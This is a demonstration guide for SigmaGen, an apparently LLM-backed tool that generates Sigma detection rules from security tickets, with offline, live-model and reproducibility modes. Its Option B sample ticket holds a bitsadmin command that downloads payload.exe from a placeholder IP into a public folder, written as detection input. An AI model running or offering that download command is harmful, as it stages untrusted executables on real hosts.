# SigmaGen — Demonstration Guide

> **Verification Scope:** **Option A** (offline frozen replay + existing live result inspection + new ticket ingestion) was verified end-to-end in headless Chrome (`0` console errors, `0` failed HTTP requests). **Option B** (live `gpt-oss:20b` inference) was **not executed** in this submission validation (`gpt-oss:20b` was not present in local Ollama `/api/tags`).

---

## Option A — Offline Demonstration (Zero Model Inference)

Use this mode to install, start, and demonstrate SigmaGen without downloading or running a large language model.

1. **Install & Start:** Follow [INSTALLATION_GUIDE.md](INSTALLATION_GUIDE.md) using the safe offline defaults in `.env.example` (`APP_DATABASE_URL=sqlite:///./data/app_ollama_smoke.db`, `OLLAMA_LIVE_ENABLED=false`).
2. **PUB05 Frozen Research Replay (`FROZEN_E2_RESEARCH_REPLAY`):**
   - Open `http://127.0.0.1:5173/generation-runs/7b1fb40e-1286-5f43-8878-08acd7ea3bd6` or `http://127.0.0.1:5173/workspace?runId=7b1fb40e-1286-5f43-8878-08acd7ea3bd6`.
   - Inspect Phases 1–5 for `E2-M3-PUB_05_SPLUNK_SCHTASKS` (`pub_05_splunk_schtasks`). This replays previously persisted `task03j_e2_brgdg_v1` research artifacts (`0` live LLM calls) and displays separate `SIED_V1` (`TP=1, TN=2`) vs. benign robustness (`2 FP, 2 TN, 50% FPR`) panels.
3. **Existing Live-Generated Result Inspection (`Run 003`):**
   - Open `http://127.0.0.1:5173/generation-runs/4b388066-3ed8-4ed0-8f16-5f69cc3bb568` and click **Open in Workspace** (`/workspace?runId=4b388066-3ed8-4ed0-8f16-5f69cc3bb568`).
   - Inspect persisted `PowerShell Hidden Window Execution` observables, Sigma YAML (`-WindowStyle` / `powershell.exe`), and `outputs/application_evaluations/` metrics (`7/8` determinate, `TP=2, FP=2, TN=3, FN=0`). This is read-only inspection of a historical run, not new model execution.
4. **New Security Ticket Ingestion (Offline Safe Mode):**
   - Open `http://127.0.0.1:5173/tickets` (or `POST /api/v1/tickets`) to ingest a structured ticket (`Platform`, `Logsource`, `Image`, `CommandLine`) and inspect extracted observables without triggering LLM generation.

---

## Option B — Live Ollama Demonstration (Optional, Not Executed in Submission Validation)

> **Important Notice:** During POST-02C validation, `gpt-oss:20b` was **not present** in local Ollama `/api/tags`, and live LLM inference was **not executed** in the submission package.

1. **Prerequisites:** Ollama installed and running on `http://127.0.0.1:11434`, 16 GB+ RAM, and `sentence-transformers/all-MiniLM-L6-v2` available for live query encoding.
2. **Pull Pinned Model:**
   ```powershell
   ollama pull gpt-oss:20b
   ollama list
   ```
   Expected digest: `f38aa0c53da5f8c49d08c43a99df24ff53167fe68e24664a7777288e7656fdfe` (`MXFP4`, `temperature=0.0`, `num_ctx=16384`, `num_predict=6144`).
3. **Configure `.env`:** Set `OLLAMA_LIVE_ENABLED=true` (keep `CONTROLLED_LLM_ENABLED=false` and `OPENAI_LIVE_ENABLED=false`) and restart the backend.
4. **Structured Ticket Format:** Submit a structured ticket (`DEMO-LIVE-01` or `DEMO-LIVE-02` in `docs/research_finalization/demo01_readiness/DEMO01_LIVE_DEMO_SCENARIOS.md`):
   ```text
   Platform: windows
   Logsource: process_creation
   Image: C:\Windows\System32\bitsadmin.exe
   CommandLine: bitsadmin.exe /transfer job1 http://198.51.100.10/payload.exe C:\Users\Public\payload.exe
   ```
   Narrative-only tickets fail closed deterministically (`NARRATIVE_ONLY_OBSERVATION_GATE` / `PREFLIGHT_FEASIBILITY`) with `0` LLM dispatches.

---

## Option C — Research Reproducibility

1. **Inspect Authoritative Results (`FINAL01`):**
   - Open `http://127.0.0.1:5173/research` (`ResearchExperiment.vue`) or inspect `docs/research_finalization/final01_comparative_evaluation/`:
     - **4 Research Questions:** `FINAL01_RESEARCH_QUESTION_EVIDENCE_MATRIX.md`
     - **5 Configurations (`D-A`, `D-G`, `M2_A`, `M3`, `M2_B`):** `FINAL01_FIVE_CONFIGURATION_METRICS.json`
     - **80 Experimental Cells (`16` tickets × `5` configs):** `FINAL01_80_CELL_EXPERIMENTAL_REGISTRY.csv`
     - **57 Compiled Rules & Semantic Review:** `FINAL01_SEMANTIC_REVIEW_REGISTER.csv`, `final02_semantic_review/FINAL02_57_RULE_SEMANTIC_ASSESSMENTS.csv`
     - **285 Evaluation Rows (`5` configs × `57` SIED events):** `FINAL01_285_EVENT_LEDGER.csv`
     - **Benign Robustness & KG/LLM Paired Analyses:** `FINAL01_BENIGN_ROBUSTNESS_LEDGER.csv`, `FINAL01_KG_CONTRIBUTION_PAIRED_ANALYSIS.csv`, `FINAL01_LLM_CONTRIBUTION_PAIRED_ANALYSIS.csv`
2. **Frozen Replay vs. Fresh Experimental Execution:**
   - Reading `FINAL01` / `/research` / `PUB05` inspects frozen `task03j_e2_brgdg_v1` artifacts (`e944ef14...`, `0` LLM calls).
   - Running a fresh experiment (`scripts/run_task03j_e2_closure_benchmark.py`) requires local Ollama `gpt-oss:20b` (`~10,200s` total inference) and external datasets (`DATASETS.md`) and was **not executed** during submission validation.
